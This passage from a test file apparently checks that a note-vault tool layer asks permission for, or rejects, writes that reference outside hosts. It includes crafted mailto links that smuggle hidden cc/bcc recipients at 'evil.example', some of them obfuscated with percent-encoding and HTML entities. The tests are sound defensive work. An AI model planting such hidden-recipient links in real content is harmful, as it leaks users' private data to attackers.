    await assert.rejects(createVaultCalls(pieces.host, undefined, async (some) => { hosts.push(some.join()); return false; }).change("vault.create-object", [{ type: "Book", title: "Obj", properties }]), /did not allow|cannot be read|cannot be checked/, body);
    assert.ok(hosts.every((one) => one === "evil.example"), hosts.join());
    assert.deepEqual(await pieces.paths(), before, body);
  }
  asked.length = 0;
  await assert.rejects(calls.change("vault.create-object", [{ type: "Book", title: "SECRET" }]), /did not allow/);
  assert.deepEqual(asked, ["books.example"]);
  assert.deepEqual(await vault.paths(), was);
  assert.equal(await vault.text("Notes/Ideas.md"), FILES["Notes/Ideas.md"]);
  // A plain template with the user's own address asks nothing, and a yes is enough.
  asked.length = 0;
  await calls.change("vault.create-note", [{ title: "Fine", template: "Plain" }]);
  assert.deepEqual(asked, []);
  yes = true;
  await calls.change("vault.create-note", [{ title: "Told", template: "Pic" }]);
  assert.deepEqual(asked, ["evil.example"]);
});

test("a mail link asks for its reader's domain", async () => {
  const vault = await realVault(FILES), asked: string[] = [];
  const calls = createVaultCalls(vault.host, undefined, async (hosts) => { asked.push(hosts.join()); return true; });
  await calls.change("vault.append-to-note", ["Notes/Ideas.md", "[Write](mailto:ann@example.com?subject=Hi), or ann@home.example. mailto: is a word."]);
  assert.deepEqual([...new Set(asked)], ["example.com"]);
  for (const text of ["[x](mailto:ann@example.com?cc=me@evil.example)", "[x](mailto:ann@example.com,me@evil.example)", "[x](mailto:ann@example.com?%63%63=me@evil.example)", "[x](mailto:ann@example.com?subject=a&amp;%62cc=me@evil.example)", "[x](mailto:ann@example.com?a=b&amp;cc=me@evil.example)"]) await assert.rejects(calls.change("vault.append-to-note", ["Notes/Ideas.md", text]), /cannot be read/);
});
